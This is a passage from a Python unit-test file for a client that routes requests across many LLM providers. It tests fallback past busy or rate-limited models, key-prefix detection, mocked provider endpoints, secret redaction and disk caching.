        text, model = asyncio.run(llm.complete("generate", "sys", "user"))
        self.assertEqual(model, "meta/llama-3.1-8b-instruct")
        self.assertEqual(self.asked[0], "qwen/qwen3-235b-a22b")       # tried, was busy, moved on
        self.asked.clear()
        self.p.resolved.clear()
        self.p.saved.put("model", "qwen/qwen3-235b-a22b")
        asyncio.run(llm.complete("generate", "sys", "user"))
        self.assertNotIn("qwen/qwen3-235b-a22b", self.asked)          # cooling down: not retried

    def test_all_busy_gives_a_plain_message(self):
        self.busy.update(self.CATALOG)
        with self.assertRaises(llm.LLMError) as ctx:
            asyncio.run(llm.complete("generate", "sys", "user"))
        self.assertIn("busy right now", str(ctx.exception))
        self.assertNotIn("{", str(ctx.exception))                       # no raw JSON

    def test_env_setting_wins_over_remembered_model(self):
        self.p.saved.put("model", "meta/llama-3.1-8b-instruct")
        os.environ["AIT_NVIDIA_EXPLAIN_MODEL"] = "my/choice"
        self.assertEqual(self.p.preferred("explain"), "my/choice")

    def test_ranking_puts_small_models_first(self):
        ranked = self.p.rank(self.CATALOG)
        self.assertLess(ranked.index("meta/llama-3.1-8b-instruct"), ranked.index("qwen/qwen3-235b-a22b"))
        self.assertNotIn("nv-embedqa-e5-v5", ranked)


class OpenRouterTest(ProviderTestBase):
    NAME = "openrouter"
    ENV = {"OPENROUTER_API_KEY": "sk-or-v1-test"}
    CATALOG = ["anthropic/claude-sonnet-5-5", "openai/gpt-oss-20b:free",
               "meta-llama/llama-3.3-70b-instruct:free", "mistralai/mistral-small-3.2:free",
               "openai/text-embedding-3-small"]

    def answer(self, model, request):
        import httpx
        if model == "mistralai/mistral-small-3.2:free":
            return self.ok("fine")
        if model == "openai/gpt-oss-20b:free":     # OpenRouter puts some failures inside a 200
            return httpx.Response(200, json={"error": {"code": 429, "message": "Rate limit exceeded"}})
        if model.endswith(":free"):
            return httpx.Response(429, json={"error": {"message": "free-models-per-day"}})
        return httpx.Response(402, json={"error": {"message": "Insufficient credits"}})

    def test_free_models_first_and_paid_skipped(self):
        ranked = self.p.rank(self.CATALOG)
        self.assertTrue(all(m.endswith(":free") for m in ranked[:3]))
        self.assertNotIn("openai/text-embedding-3-small", ranked)

    def test_cascades_past_rate_limits_to_a_working_free_model(self):
        text, model = asyncio.run(llm.complete("explain", "sys", "user"))
        self.assertEqual((text, model), ("fine", "mistralai/mistral-small-3.2:free"))
        self.assertNotIn("anthropic/claude-sonnet-5-5", self.asked)   # paid, never needed

    def test_chosen_paid_model_without_credits_moves_on(self):
        os.environ["AIT_OPENROUTER_MODEL"] = "anthropic/claude-sonnet-5-5"
        _, model = asyncio.run(llm.complete("why", "sys", "user"))
        self.assertEqual(model, "mistralai/mistral-small-3.2:free")
        self.assertEqual(self.asked[0], "anthropic/claude-sonnet-5-5")

    def test_key_prefix_picks_openrouter(self):
        self.assertEqual(llm._owner("sk-or-v1-abc", "anthropic"), "openrouter")
        self.assertEqual(llm._owner("sk-ant-abc", "openrouter"), "anthropic")
        self.assertEqual(llm._owner("nvapi-abc", "anthropic"), "nvidia")
        self.assertEqual(llm._provider()[0], "openrouter")


class OllamaTest(ProviderTestBase):
    NAME = "ollama"
    ENV = {}
    CATALOG = ["nomic-embed-text:latest", "qwen2.5-coder:7b", "llama3.2:3b"]

    def setUp(self):
        super().setUp()
        self.p.running = lambda: True                 # pretend Ollama is up
        llm._settings.put("provider", "ollama")

    def tearDown(self):
        del self.p.running
        super().tearDown()

    def answer(self, model, request):
        self.assertNotIn("authorization", request.headers)   # no key for local models
        return self.ok("local " + model)

    def test_uses_installed_model_smallest_first(self):
        text, model = asyncio.run(llm.complete("generate", "sys", "user"))
        self.assertEqual(model, "llama3.2:3b")
        self.assertEqual(text, "local llama3.2:3b")

    def test_no_models_installed(self):
        self.CATALOG = ["nomic-embed-text:latest"]
        with self.assertRaises(llm.LLMError) as ctx:
            asyncio.run(llm.complete("generate", "sys", "user"))
        self.assertIn("ollama pull", str(ctx.exception))

    def test_not_running(self):
        self.p.running = lambda: False
        with self.assertRaises(llm.MissingKey) as ctx:
            llm._provider()
        self.assertIn("Ollama isn't running", str(ctx.exception))

    def test_use_switches_provider(self):
        self.assertIn("Switched to ollama", llm.use("ollama"))
        self.assertTrue(llm.use("bogus").startswith("ERR:"))
        os.environ["OPENROUTER_API_KEY"] = "sk-or-v1-x"
        llm._key_cache = (0.0, {})
        llm.use("auto")
        self.assertEqual(llm._provider()[0], "openrouter")         # auto: keys before Ollama
        os.environ.pop("OPENROUTER_API_KEY")


class EveryProviderTest(unittest.TestCase):
    """Each provider, one by one, against a fake server shaped like its real API."""

    # provider: (key or "" for local, /models reply (None = endpoint missing), model expected)
    CASES = {
        "openrouter": ("sk-or-v1-x", {"data": [{"id": "meta-llama/llama-3.3-70b-instruct:free"}]},
                       "meta-llama/llama-3.3-70b-instruct:free"),
        "groq": ("gsk_" + "a" * 30, {"data": [{"id": "whisper-large-v3"}, {"id": "llama-3.1-8b-instant"}]},
                 "llama-3.1-8b-instant"),
        "cerebras": ("csk-" + "a" * 30, {"data": [{"id": "llama3.1-8b"}]}, "llama3.1-8b"),
        "gemini": ("AIza" + "a" * 35, {"data": [{"id": "models/text-embedding-004"},
                                                {"id": "models/gemini-2.5-flash"}]}, "gemini-2.5-flash"),
        "together": ("tok", [{"id": "black-forest-labs/FLUX.1-schnell", "type": "image"},
                             {"id": "meta-llama/Llama-3.3-70B-Instruct-Turbo", "type": "chat"}],
                     "meta-llama/Llama-3.3-70B-Instruct-Turbo"),
        "fireworks": ("fw_" + "a" * 30, {"data": [{"id": "accounts/fireworks/models/llama-v3p1-8b-instruct"}]},
                      "accounts/fireworks/models/llama-v3p1-8b-instruct"),
        "nvidia": ("nvapi-x", {"data": [{"id": "openai/gpt-oss-20b"}]}, "openai/gpt-oss-20b"),
        "ollama": ("", {"data": [{"id": "nomic-embed-text"}, {"id": "llama3.2:3b"}]}, "llama3.2:3b"),
        "lmstudio": ("", {"data": [{"id": "mlx-community/qwen2.5-coder-7b-instruct-4bit"}]},
                     "mlx-community/qwen2.5-coder-7b-instruct-4bit"),
        "mlx": ("", None, "default_model"),           # mlx_lm.server may not list models
        "llamacpp": ("", None, "default"),             # llama-server serves its one model
        "llamafile": ("", {"data": [{"id": "Llama-3.2-3B-Instruct.Q6_K.llamafile"}]},
                      "Llama-3.2-3B-Instruct.Q6_K.llamafile"),
        "localai": ("", {"data": [{"id": "phi-3-mini"}]}, "phi-3-mini"),
        "jan": ("", {"data": [{"id": "llama3.2-3b-instruct"}]}, "llama3.2-3b-instruct"),
        "gpt4all": ("", {"data": [{"id": "Llama 3.2 3B Instruct"}]}, "Llama 3.2 3B Instruct"),
        "exo": ("", {"data": [{"id": "llama-3.2-3b"}]}, "llama-3.2-3b"),
    }

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        store.CACHE_DIR = self.tmp.name

    def tearDown(self):
        self.tmp.cleanup()

    def test_covers_every_provider(self):
        self.assertEqual(set(self.CASES), set(llm.PROVIDERS))

    def test_each_provider_answers(self):
        import httpx, json
        for name, (key, catalog, expected) in self.CASES.items():
            with self.subTest(provider=name):
                p = llm.PROVIDERS[name]
                p.saved, p.models, p.resolved, p.cooldown = store.DiskCache(name), [], {}, {}
                for env in (p.model_env, p.suggest_env):
                    os.environ.pop(env, None)
                seen = []

                def handler(request, catalog=catalog, seen=seen):
                    if request.url.path.endswith("/models"):
                        return httpx.Response(404) if catalog is None else httpx.Response(200, json=catalog)
                    seen.append((request.url.path, json.loads(request.content)["model"],
                                 request.headers.get("authorization")))
                    return httpx.Response(200, json={"choices": [{"message": {"content": "hi"}}]})

                llm._clients[name] = httpx.AsyncClient(base_url=p.base_url,
                                                       transport=httpx.MockTransport(handler))
                try:
                    text, model = asyncio.run(p.complete(key, "explain", "sys", "user"))
                finally:
                    llm._clients.pop(name, None)
                self.assertEqual((text, model), ("hi", expected))
                path, sent_model, auth = seen[-1]
                self.assertTrue(path.endswith("/chat/completions"), path)
                self.assertEqual(auth, f"Bearer {key}" if key else None)   # local: no key sent

    def test_key_prefixes(self):
        for key, owner in [("sk-ant-x", "anthropic"), ("sk-or-v1-x", "openrouter"), ("gsk_x", "groq"),
                           ("csk-x", "cerebras"), ("AIzaX", "gemini"), ("fw_x", "fireworks"),
                           ("nvapi-x", "nvidia"), ("0123abcd", "together")]:
            self.assertEqual(llm._owner(key, "together"), owner, key)

    def test_new_keys_are_redacted(self):
        for key in ("gsk_" + "A1b2" * 8, "csk-" + "A1b2" * 8, "fw_" + "A1b2" * 8):
            self.assertNotIn(key, context.redact(f"export KEY={key}"))
            self.assertNotIn(key, context.redact(f"curl -H {key}"))

    def test_local_servers_say_how_to_start(self):
        for name in llm.LOCAL:
            p = llm.PROVIDERS[name]
            self.assertTrue(p.base_url.startswith("http://localhost:"), name)
            self.assertIn(p.label, str(p.unreachable(OSError())))

    def test_auto_order_tries_keys_before_local_servers(self):
        first_local = min(llm.AUTO.index(n) for n in llm.LOCAL if n in llm.AUTO)
        self.assertTrue(all(llm.AUTO.index(n) < first_local for n in llm.KEYS))


class DiskCacheTest(unittest.TestCase):
    def test_round_trip_and_eviction(self):
        with tempfile.TemporaryDirectory() as d:
            store.CACHE_DIR = d
            cache = store.DiskCache("t", max_items=2)
            cache.put("a", 1)
            cache.put("b", 2)
            cache.put("c", 3)
            self.assertIsNone(cache.get("a"))
            self.assertEqual(store.DiskCache("t").get("c"), 3)   # persisted to disk


if __name__ == "__main__":
    unittest.main()
